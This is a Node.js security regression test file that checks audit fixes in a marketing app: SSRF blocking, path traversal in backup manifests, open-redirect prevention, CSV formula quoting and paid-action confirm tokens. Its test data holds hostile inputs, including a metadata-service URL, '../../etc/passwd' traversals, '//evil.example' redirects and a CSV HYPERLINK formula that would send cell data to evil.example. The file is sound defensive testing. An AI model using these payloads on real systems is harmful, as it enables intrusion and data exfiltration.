// The fixes from the 2026-10-27 security audit (docs/security/2026-10-27/), one section each. Dummy data, throwaway folders and a throwaway server; nothing spends.
//   1. the public /r/<token> route never reads the vault per visitor (and a cap on how many run at once)
//   2. a "//" (or "./", "../") in the companion path no longer skips the daily paid-job ceiling
//   3. paid actions asked for by the MCP carry a server-signed confirm token bound to the price
//   4. the MCP's placement fetch refuses loopback / LAN / link-local
//   5. R2 manifest names can't leave the target folder
//   6. the login `next` can't become a protocol-relative URL
//   7. small ones: LinkMap result depth, workspace caps, CSV formulas, intake parsing time, the placement monitor and the trash
// Run: node test/security_fixes_check.mjs        (the .ts imports run on node's own type stripping, like the other server checks)
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import zlib from "node:zlib";
import { Readable } from "node:stream";
import { DatabaseSync } from "node:sqlite";
import { openReportStore } from "../server/reportStore.mjs";
import { createReportService } from "../server/reportService.mjs";
import { createInFlightCap } from "../server/inFlight.mjs";
import { createCompanionMount, canonicalSub } from "../server/companionMount.mjs";
import { createPaidConfirm, canonical } from "../server/paidConfirm.mjs";
import { safeNext } from "../server/auth.mjs";
import { isPlainName, manifestKey, placeInside } from "../server/backupNames.mjs";
import { createRestoreDrill } from "../server/restoreDrill.mjs";
import { MAX_PAYLOAD_DEPTH, checkPayload, nestedDeeperThan } from "../server/lmQueue.mjs";
import { guardPayload } from "../server/lmGuard.mjs";
import { MAX_OPEN_REQUESTS, MAX_PATCHES, MAX_REVISIONS_PER_ITEM, createWorkspaceStore } from "../server/lmWorkspaceStore.mjs";
import { createPlacementMonitor } from "../server/placementMonitor.mjs";
import { placementFetch } from "../mcp/placementFetch.mjs";
import { callsCsv } from "../src/lib/spend/ledger.ts";
import { MAX_ANSWER_CHARS, parseNamedPrices, parseNamedWarranties } from "../src/lib/client/fillParse.ts";
import { checkPlacementDetailed } from "../src/lib/placement/checkPlacement.ts";
import { monthlyReport } from "./lib/brandFixture.ts";
import { startThrowawayServer } from "./lib/throwawayServer.mjs";

const ok = (m) => console.log(`  ✓ ${m}`);
const tmp = (p) => fs.mkdtempSync(path.join(os.tmpdir(), p));

// ---- 1. the public report link ---------------------------------------------------------------------------------------------------------
{
  const { store } = await openReportStore(":memory:");
  const tables = { project: [{ id: "c1", name: "Gulf Coast Tint and Detail" }, { id: "c2", name: "Second Shop" }], reportAgency: [] };
  let reads = 0;
  const vault = { read: async () => (reads++, await new Promise((r) => setTimeout(r, 15)), { tables: structuredClone(tables) }) };
  let t = Date.UTC(2026, 10, 5, 12);
  const svc = createReportService({ store, vault, buildFor: async () => monthlyReport(), sendJson() {}, now: () => t, log: { warn() {} } });
  await svc.build({ clientId: "c1", month: "2026-10" });
  store.approve({ client: "c1", month: "2026-10", by: "owner", now: 1 });
  const token = store.setShare({ client: "c1", month: "2026-10", on: true }).shareToken;
  const afterBuild = reads;

  // 20 visitors at once on a cold start: ONE read between them (single flight), not 40.
  const first = await Promise.all(Array.from({ length: 20 }, () => svc.shared(token)));
  assert.ok(first.every((h) => h && h.html), "every visitor gets the report");
  assert.equal(reads - afterBuild, 1, "20 parallel hits on a cold start share one read");
  // After that, hits do not touch the vault at all.
  const warm = reads;
  const second = await Promise.all(Array.from({ length: 20 }, () => svc.shared(token)));
  assert.ok(second.every((h) => h?.html));
  assert.equal(reads, warm, "20 more parallel hits: the vault is not read");
  assert.equal(await svc.shared("nope"), null, "an unknown token is a miss, with no read");
  assert.equal(reads, warm);
  ok("20 parallel hits on /r/<token> share one vault read; the next 20 read nothing; an unknown token reads nothing");

  // A client moved to the trash stops being served within the period: the stale copy is served ONCE while a single refresh runs.
  tables.project[0].trashedAt = t;
  assert.ok(await svc.shared(token), "inside the period the remembered answer stands");
  t += 31_000;
  const stale = await svc.shared(token); // starts the one background refresh
  assert.ok(stale, "the stale copy is served, the visitor does not wait on the vault");
  await new Promise((r) => setTimeout(r, 60));
  assert.equal(await svc.shared(token), null, "after the refresh the trashed client's link is a 404");
  tables.project[0].trashedAt = null;
  t += 31_000;
  await svc.shared(token);
  await new Promise((r) => setTimeout(r, 60));
  assert.ok(await svc.shared(token), "restored: the link works again");
  ok("trashed → the link stops within 30 s (one refresh, served stale meanwhile); restored → it works again");

  // The service reads the vault fresh when asked to (liveTtlMs 0): what the older checks rely on.
  const fresh = createReportService({ store, vault, buildFor: async () => monthlyReport(), sendJson() {}, now: () => t, log: { warn() {} }, liveTtlMs: 0 });
  const r0 = reads;
  await fresh.shared(token);
  await fresh.shared(token);
  assert.equal(reads - r0, 2);

  const cap = createInFlightCap(4);
  const held = [1, 2, 3, 4].map(() => cap.enter());
  assert.ok(held.every(Boolean));
  assert.equal(cap.enter(), null, "the fifth at once is refused (the route answers 503)");
  held[0]();
  held[0]();
  assert.ok(cap.enter(), "a release frees one slot, once");
  assert.equal(cap.enter(), null);
  ok("the in-flight cap refuses beyond its limit and frees a slot once per release");
}

// ---- 2. the companion path ------------------------------------------------------------------------------------------------------------
{
  assert.deepEqual(canonicalSub("/api/companion/v1/jobs", ""), { path: "/v1/jobs", search: "" });
  for (const p of ["/api/companion//v1/jobs", "/api/companion/./v1/jobs", "/api/companion/x/../v1/jobs", "/api/companion/%2e/v1/jobs", "/api/companion///v1//jobs", "/api/companion/v1/jobs/"]) {
    assert.equal(canonicalSub(p, "?a=1").path.replace(/\/$/, ""), "/v1/jobs", p);
  }
  assert.equal(canonicalSub("/api/companion/../../etc/passwd", ""), null, "a path that climbs out of the prefix is refused");
  assert.equal(canonicalSub("/api/companion/..", ""), null);

  process.env.MAX_AHREFS_UNITS_PER_DAY = "10";
  const answers = [];
  const sendJson = (res, status, body) => answers.push({ status, body });
  const mount = createCompanionMount({ token: "t", stateDir: tmp("ranklens-sec-"), sendJson });
  const body = JSON.stringify({ kind: "domain-traffic", provider: { name: "ahrefs", apiKey: "dummy" }, items: Array.from({ length: 25 }, (_, i) => ({ id: String(i), domain: `d${i}.example` })) });
  const post = async (pathname) => {
    answers.length = 0;
    const req = Readable.from([Buffer.from(body)]);
    req.method = "POST";
    req.headers = {};
    await mount.handle(req, {}, pathname, "");
    return answers[0];
  };
  const base = await post("/api/companion/v1/jobs");
  assert.equal(base.status, 429, "the plain path hits the ceiling");
  for (const p of ["/api/companion//v1/jobs", "/api/companion/./v1/jobs", "/api/companion/x/../v1/jobs", "/api/companion/%2e/v1/jobs", "/api/companion///v1/jobs"]) {
    const r = await post(p);
    assert.equal(r.status, 429, `${p} gets the same 429`);
    assert.deepEqual(r.body, base.body, `${p} gets the same answer`);
  }
  assert.equal((await mount.spend.status?.())?.ahrefsUnits ?? 0, 0, "nothing was counted as spent");
  ok("/api/companion//v1/jobs, /./, /x/../ and /%2e/ all meet the same 429 as the plain path (the guard keys on the canonical path)");
}

// ---- 3. the confirm token ---------------------------------------------------------------------------------------------------------------
{
  let clock = 1_800_000_000_000;
  const paid = createPaidConfirm({ secret: "a".repeat(64), now: () => clock });
  const mcp = (extra = {}) => ({ headers: { "x-ranklens-source": "claude-mcp", ...extra } });
  const person = { headers: {} };
  const args = { route: "POST /api/market/run", params: { client: "c1", force: false }, priceUsd: 0.5, summary: "x" };

  assert.equal(paid.gate(person, args), null, "a person in the app is not gated");
  assert.equal(paid.gate(mcp(), { ...args, priceUsd: 0 }), null, "a free action needs no confirm");
  const bare = paid.gate(mcp(), args);
  assert.equal(bare.status, 428, "the MCP without a token gets the quote and nothing runs");
  assert.equal(bare.body.quote.priceUsd, 0.5);
  const token = bare.body.quote.confirmToken;
  const quoteOnly = paid.gate(mcp({ "x-ranklens-quote": "1" }), { ...args, priceUsd: 0 });
  assert.equal(quoteOnly.status, 200, "a quote request never runs, even at a price of nothing");
  assert.equal(paid.gate(mcp({ "x-ranklens-quote": "1", "x-ranklens-confirm": token }), args).status, 200, "a quote request with a token is still only a quote");

  assert.equal(paid.gate(mcp({ "x-ranklens-confirm": token }), args), null, "the right token goes through");
  assert.equal(paid.gate(mcp({ "x-ranklens-confirm": token }), { ...args, priceUsd: 0.4 }), null, "a lower price than quoted is fine");
  const bad = (a, hdr = token) => paid.gate(mcp({ "x-ranklens-confirm": hdr }), a);
  assert.equal(bad({ ...args, priceUsd: 0.6 }).body.code, "confirm-token-price-changed", "a higher price than quoted is refused");
  assert.equal(bad({ ...args, route: "POST /api/ai/tick" }).body.code, "confirm-token-invalid", "a token for another route");
  assert.equal(bad({ ...args, params: { client: "c2", force: false } }).body.code, "confirm-token-invalid", "a token for another client");
  assert.equal(bad({ ...args, params: { client: "c1", force: true } }).body.code, "confirm-token-invalid", "a token for other parameters");
  assert.equal(bad(args, `0.${token.split(".").slice(1).join(".")}`).body.code, "confirm-token-invalid", "the price in a token cannot be edited down");
  assert.equal(bad(args, "garbage").body.code, "confirm-token-invalid");
  assert.equal(bad(args, token.slice(0, -2) + "xx").body.code, "confirm-token-invalid", "a forged signature");
  const other = createPaidConfirm({ secret: "b".repeat(64), now: () => clock });
  assert.equal(other.gate(mcp({ "x-ranklens-confirm": token }), args).body.code, "confirm-token-invalid", "a token from another server key");
  clock += 16 * 60_000;
  assert.equal(bad(args).body.code, "confirm-token-expired", "after 15 minutes");
  assert.equal(canonical({ b: 1, a: [2, { d: 1, c: 2 }] }), canonical({ a: [2, { c: 2, d: 1 }], b: 1 }), "parameters hash the same whatever the key order");
  ok("MCP paid calls: quote first, token bound to route + parameters + price, expiry, forgery and price rises refused; people and free actions are not gated");
}

// ---- 3b. through a real server -----------------------------------------------------------------------------------------------------------
{
  const srv = await startThrowawayServer({ env: { MAX_AHREFS_UNITS_PER_DAY: "10" } });
  try {
    const H = { cookie: srv.cookie, "sec-fetch-site": "same-origin", "content-type": "application/json" };
    const MCP = { ...H, "x-ranklens-source": "claude-mcp", "x-ranklens-tool": "check" };
    const call = async (p, headers, body) => {
      const r = await fetch(srv.base + p, { method: "POST", headers, body: JSON.stringify(body ?? {}) });
      return { status: r.status, body: await r.json().catch(() => null) };
    };
    // serp-jobs/start, which spent with no confirm at all
    const spec = { client: "c1", kind: "check", depth: 20, entries: [{ keyword: "ceramic coating", location: "Naples,Florida,United States", device: "desktop" }] };
    const bare = await call("/api/market/serp-jobs/start?client=c1", MCP, spec);
    assert.equal(bare.status, 428);
    assert.equal(bare.body.code, "confirm-token-required");
    const q = await call("/api/market/serp-jobs/start?client=c1", { ...MCP, "x-ranklens-quote": "1" }, spec);
    assert.equal(q.status, 200);
    assert.ok(q.body.quote.confirmToken && q.body.quote.priceUsd > 0);
    const other = await call("/api/market/serp-jobs/start?client=c1", { ...MCP, "x-ranklens-confirm": q.body.quote.confirmToken }, { ...spec, entries: [{ ...spec.entries[0], keyword: "something else" }] });
    assert.equal(other.status, 409, "a token for one list is no good for another");
    assert.equal(other.body.code, "confirm-token-invalid");
    const through = await call("/api/market/serp-jobs/start?client=c1", { ...MCP, "x-ranklens-confirm": q.body.quote.confirmToken }, spec);
    assert.ok(![428, 409].includes(through.status), `the right token passes the gate (answered ${through.status})`);
    // a person in the app is not asked for a token
    const app = await call("/api/market/serp-jobs/start?client=c1", H, spec);
    assert.ok(![428, 409].includes(app.status), "a person in the app is not gated");

    // companion jobs: a paid kind from the MCP needs the token; the ceiling still stands behind it
    const job = { kind: "domain-traffic", provider: { name: "ahrefs", apiKey: "dummy" }, items: Array.from({ length: 25 }, (_, i) => ({ id: String(i), domain: `d${i}.example` })) };
    assert.equal((await call("/api/companion/v1/jobs", MCP, job)).status, 428);
    const cq = await call("/api/companion/v1/jobs", { ...MCP, "x-ranklens-quote": "1" }, job);
    assert.equal(cq.status, 200);
    const withToken = await call("/api/companion/v1/jobs", { ...MCP, "x-ranklens-confirm": cq.body.quote.confirmToken }, job);
    assert.equal(withToken.status, 429, "with the token the daily ceiling still refuses it");
    // quote requests don't use up the 10-a-minute spend bucket (a preview is two calls); a person's own header doesn't buy that exemption
    for (let i = 0; i < 15; i++) assert.equal((await call("/api/companion/v1/jobs", { ...MCP, "x-ranklens-quote": "1" }, job)).status, 200, `quote ${i}`);
    // the // path through the real server
    const plain = await call("/api/companion/v1/jobs", H, job);
    const slashed = await call("/api/companion//v1/jobs", H, job);
    assert.equal(plain.status, 429);
    assert.equal(slashed.status, 429);
    assert.deepEqual(slashed.body, plain.body, "both paths: the same 429");
    const scheme = await call("/api/companion//x/v1/jobs", H, job);
    assert.notEqual(scheme.status, 200, "the old bypass path starts nothing");
    assert.equal(((await srv.app("GET", "/api/spend")).body?.ahrefsUnits ?? 0) || 0, 0);
    ok("through the server: serp-jobs/start and paid companion jobs need the quote's token from the MCP; the // path meets the same 429; people are not gated");
  } finally {
    await srv.stop();
  }
}

// ---- 4. the MCP's placement fetch -------------------------------------------------------------------------------------------------------
{
  const f = placementFetch();
  for (const u of ["http://127.0.0.1:9/x", "http://localhost:9/x", "http://169.254.169.254/latest/meta-data/", "http://192.168.1.1/", "http://10.0.0.5/", "http://[::1]/"]) {
    await assert.rejects(f(u), /private (address|host) refused|not a public/i, `${u} is refused`);
  }
  const verdict = await checkPlacementDetailed("http://127.0.0.1:9/page", "client.example", { fetchImpl: f });
  assert.equal(verdict.result.outcome, "unreachable", "the check reads it as an unreachable page");
  const noFetch = await checkPlacementDetailed("https://blog.example/a", "client.example", {});
  assert.equal(noFetch.result.outcome, "unreachable", "no fetch supplied: refused, never the global fetch");
  assert.match(noFetch.result.error, /no guarded fetch/);
  ok("the placement tools' fetch refuses loopback, LAN, link-local and ::1; a check with no guarded fetch is unreachable, not a request");
}

// ---- 5. R2 manifest names ------------------------------------------------------------------------------------------------------------------
{
  for (const bad of ["../x", "..", "a/b", "a\\b", "/etc/passwd", ".hidden", "", "x\0y", "a b", 7, null]) assert.equal(isPlainName(bad), false, JSON.stringify(bad));
  for (const good of ["vault.json", "market.sqlite", "gsc-2026.sqlite", "a_b-c.1.json"]) assert.equal(isPlainName(good), true, good);
  const dir = tmp("ranklens-names-");
  assert.equal(placeInside(dir, "vault.json", ".gz"), path.join(fs.realpathSync(dir) === dir ? dir : path.resolve(dir), "vault.json.gz"));
  assert.throws(() => placeInside(dir, "../../x"), /not a plain file name/);
  assert.throws(() => placeInside(dir, "sub/x"), /not a plain file name/);
  assert.equal(manifestKey("sets/2026-10-27/vault.json.gz"), "sets/2026-10-27/vault.json.gz");
  assert.equal(manifestKey("sets/2026-10-27/vault.json.lq3x9.gz"), "sets/2026-10-27/vault.json.lq3x9.gz");
  for (const bad of ["../secrets", "sets/2026-10-27/../../x", "archive/a/2026-01-01.tar.gz", "sets/x/vault.json.gz", "sets/2026-10-27/a/b.gz"]) assert.throws(() => manifestKey(bad), /not part of a backup set/, bad);

  // the server's restore test with a hostile manifest: a file two folders above the scratch folder must be left alone
  const root = tmp("ranklens-drill-");
  const scratchRoot = path.join(root, "a", "scratch");
  fs.mkdirSync(scratchRoot, { recursive: true });
  const precious = path.join(root, "a", "precious.txt");
  fs.writeFileSync(precious, "keep me");
  const payload = zlib.gzipSync("hello");
  const sha = (await import("node:crypto")).createHash("sha256").update("hello").digest("hex");
  const hostile = { files: [{ name: "../../precious.txt", key: "sets/2026-10-27/x.gz", rawBytes: 5, sha256: sha }, { name: "ok.json", key: "sets/2026-10-27/ok.json.gz", rawBytes: 5, sha256: sha }] };
  const gets = [];
  const records = {};
  const offsite = {
    configured: true,
    completeSets: async () => [{ date: "2026-10-27" }],
    manifest: async () => hostile,
    get: async (key) => (gets.push(key), new Response(payload).body),
    record: async (k, v) => void (records[k] = v),
    setAlert: async () => {},
    status: () => ({}),
  };
  const drill = createRestoreDrill({ offsite, scratchRoot, mbps: 500, now: () => new Date("2026-11-02T10:00:00Z"), log: { log() {}, warn() {} } });
  const res = await drill.runOnce({ date: "2026-10-27" });
  assert.equal(fs.readFileSync(precious, "utf8"), "keep me", "the file outside the scratch folder is untouched");
  assert.equal(res.ok, false, "a manifest like that fails the test");
  assert.ok(res.problems.some((p) => /not a plain file name/.test(p)));
  assert.ok(!gets.includes("sets/2026-10-27/x.gz"), "the hostile entry was never downloaded");
  assert.ok(gets.includes("sets/2026-10-27/ok.json.gz"), "the honest entry still is");
  ok("manifest names must be plain file names inside the target folder and keys must be objects of the set; the restore test leaves a file outside its scratch folder alone");
}

// ---- 6. the login redirect --------------------------------------------------------------------------------------------------------------------
{
  for (const bad of ["/.//evil.example/x", "/a/..//evil.example", "/%2e//evil.example", "/./\\evil.example", "//evil.example", "/\\evil.example", "/\t/evil.example", "https://evil.example", "/..//evil.example", "/a/../..//evil.example", "/././/evil.example/p?x=1"]) {
    assert.equal(safeNext(bad), "/", JSON.stringify(bad));
  }
  for (const [good, want] of [["/", "/"], ["/clients", "/clients"], ["/a/../b", "/b"], ["/x?y=1#z", "/x?y=1#z"], ["/%2f/e", "/%2f/e"], ["/api/reports?month=2026-10", "/api/reports?month=2026-10"]]) assert.equal(safeNext(good), want, good);
  for (const v of ["/.//a", "/b/..//c", "/%2e//d"]) assert.ok(!/^\/[/\\]/.test(safeNext(v)));
  ok("safeNext: dot segments, encoded dots, backslashes and tabs can't make //host; ordinary paths are kept");
}

// ---- 7. the small ones ---------------------------------------------------------------------------------------------------------------------------
{
  // LinkMap result depth: refused at the door (400), and a stored one reads back without a throw
  let deep = {};
  const root = deep;
  for (let i = 0; i < 5000; i++) deep = deep.n = {};
  const payload = { schemaVersion: 1, value: 0.5, verdict: "buy", reasons: ["ok"], extra: root };
  assert.equal(nestedDeeperThan(payload, MAX_PAYLOAD_DEPTH), true);
  assert.equal(nestedDeeperThan({ a: [{ b: { c: [1] } }] }, MAX_PAYLOAD_DEPTH), false);
  assert.throws(() => checkPayload("score_placement", payload), (e) => e.status === 400 && /nested/.test(e.message));
  assert.doesNotThrow(() => checkPayload("score_placement", { schemaVersion: 1, value: 0.5, verdict: "buy", reasons: ["ok"] }));
  const g = guardPayload(payload);
  assert.ok(g.withheld.some((w) => w.code === "too-deep"), "a payload stored before the cap reads back, with the deep part withheld");

  // workspace caps
  const db = new DatabaseSync(":memory:");
  const ws = createWorkspaceStore({ db });
  const search = (i) => ({ query: `kw ${i}`, location: "Naples", device: "desktop", why: "x" });
  assert.equal(ws.addRequests("c1", Array.from({ length: 50 }, (_, i) => search(i))).kept.length, 50);
  for (let b = 1; b < MAX_OPEN_REQUESTS / 50; b++) ws.addRequests("c1", Array.from({ length: 50 }, (_, i) => search(b * 50 + i)));
  assert.equal(ws.requestsOf("c1", { state: "asked" }).length, MAX_OPEN_REQUESTS);
  assert.throws(() => ws.addRequests("c1", [search(99999)]), (e) => e.status === 409 && e.code === "client-cap");
  assert.equal(ws.addRequests("c2", [search(1)]).kept.length, 1, "another client is unaffected");
  const patch = (i) => ({ schemaVersion: 1, patchId: `p${i}`, page: "https://a.example/p/", handedOverAt: "2026-10-01", summary: "s", changes: [] });
  for (let i = 0; i < MAX_PATCHES; i++) ws.addPatch("c1", patch(i));
  assert.throws(() => ws.addPatch("c1", patch(MAX_PATCHES)), (e) => e.status === 409 && e.code === "client-cap");
  assert.equal(ws.addPatch("c1", patch(3)).duplicate, true, "a repeated patchId is still a duplicate, not a refusal");
  for (let i = 0; i < MAX_REVISIONS_PER_ITEM; i++) ws.addRevision("c1", "item1", { schemaVersion: 1, title: "t", text: `text ${i}` });
  assert.throws(() => ws.addRevision("c1", "item1", { schemaVersion: 1, title: "t", text: "one more" }), (e) => e.status === 409 && e.code === "client-cap");
  assert.ok(ws.addRevision("c1", "item2", { schemaVersion: 1, title: "t", text: "other item" }).id, "another item is unaffected");

  // CSV: a formula in a "what" stays text
  const csv = callsCsv([{ at: 0, client: "c", feature: "serp", what: '=HYPERLINK("http://evil.example/?"&A2,"x")', status: "ok", endpoint: "+cmd", charged: 0.1 }], (c) => c);
  const line = csv.split("\n")[1];
  assert.ok(line.includes(`"'=HYPERLINK(`), line);
  assert.ok(line.includes(",'+cmd"), line);
  assert.ok(!/(^|,)=/.test(line.replace(/"[^"]*"/g, '""')), "no cell starts with =");

  // intake parsing: linear on hostile answers, unchanged on real ones
  const timed = (f) => {
    const s = performance.now();
    f();
    return performance.now() - s;
  };
  const n = MAX_ANSWER_CHARS - 10;
  assert.ok(timed(() => parseNamedWarranties("1".repeat(n))) < 100);
  assert.ok(timed(() => parseNamedPrices(`a${" ".repeat(n)}x $5`)) < 100);
  assert.ok(timed(() => parseNamedPrices("$".repeat(n))) < 100);
  assert.ok(timed(() => parseNamedPrices(`A $5 ${"-".repeat(n)} B $6`)) < 100);
  assert.equal(parseNamedPrices("a".repeat(MAX_ANSWER_CHARS + 1) + " $5"), undefined, "over the cap: refused");
  assert.equal(parseNamedWarranties("1".repeat(MAX_ANSWER_CHARS + 1)), undefined);
  assert.deepEqual(parseNamedPrices("Standard - $600 and Deluxe - $900"), [{ name: "Standard", price: "$600" }, { name: "Deluxe", price: "$900" }]);
  assert.deepEqual(parseNamedPrices("Standard starting at $400, Premium from $900"), [{ name: "Standard", price: "starting at $400" }, { name: "Premium", price: "from $900" }]);
  assert.deepEqual(parseNamedPrices("Wear and Tear Package (Door edge guards, Door cups): $290"), [{ name: "Wear and Tear Package (Door edge guards, Door cups)", price: "$290" }]);
  assert.deepEqual(parseNamedWarranties("4 Years on Preferred and 8 year on Premium"), [{ name: "Preferred", warranty: "4 Years" }, { name: "Premium", warranty: "8 year" }]);
  assert.deepEqual(parseNamedWarranties("limited lifetime on Elite, 5-year on Basic"), [{ name: "Elite", warranty: "limited lifetime" }, { name: "Basic", warranty: "5-year" }]);

  // the placement monitor skips a client in the trash
  const T0 = Date.now();
  const tables = {
    project: [
      { id: "live", name: "Live client", domain: "live.example" },
      { id: "trashed", name: "Trashed client", domain: "gone.example", trashedAt: T0 - 86_400_000, purgeAt: T0 + 29 * 86_400_000 },
      { id: "gone", name: "Deleted client", domain: "deleted.example", deletedAt: T0 - 1000 },
    ],
    linkPlanItem: [
      { id: "l1", projectId: "live", status: "verified", liveUrl: "https://blog1.example/a", targetPage: "https://live.example/x/", anchorText: "x", createdAt: 1, updatedAt: 1 },
      { id: "l2", projectId: "trashed", status: "verified", liveUrl: "https://blog2.example/b", targetPage: "https://gone.example/x/", anchorText: "x", createdAt: 1, updatedAt: 1 },
      { id: "l3", projectId: "gone", status: "verified", liveUrl: "https://blog3.example/c", targetPage: "https://deleted.example/x/", anchorText: "x", createdAt: 1, updatedAt: 1 },
    ],
    placementKit: [], placementVersion: [], syndication: [{ id: "s1", projectId: "trashed", url: "https://syn.example/p", prReleaseId: "r1", linkPresent: true }], prRelease: [], annotation: [],
  };
  const vault = { read: async () => ({ mtimeMs: 1, tables: structuredClone(tables) }), patch: async () => ({ ok: true, status: 200, body: { ok: true, mtimeMs: 2 } }) };
  const checked = [];
  const indexed = [];
  const check = async (job) => (checked.push(job.url), { result: { checkedAt: Date.now(), statusCode: 200, found: true, outcome: "verified", rel: "dofollow" }, changed: false });
  const indexer = async (url) => (indexed.push(url), { status: "indexed", method: "dataforseo-site-query", checkedAt: Date.now() });
  const monitor = createPlacementMonitor({ vault, check, indexer, stateFile: path.join(tmp("pm-"), "m.json"), now: () => T0, log: { log() {}, warn() {} } });
  await monitor.run();
  assert.deepEqual(checked, ["https://blog1.example/a"], "only the live client's page is fetched");
  assert.deepEqual(indexed, ["https://blog1.example/a"], "only the live client's page is asked about (paid)");
  ok("LinkMap results nest at most 32 deep (and read back safely); workspace tables are capped per client; CSV formulas are quoted; intake parsing is linear and capped; the placement monitor skips trashed and deleted clients");
}

console.log("security fixes: all checks passed");
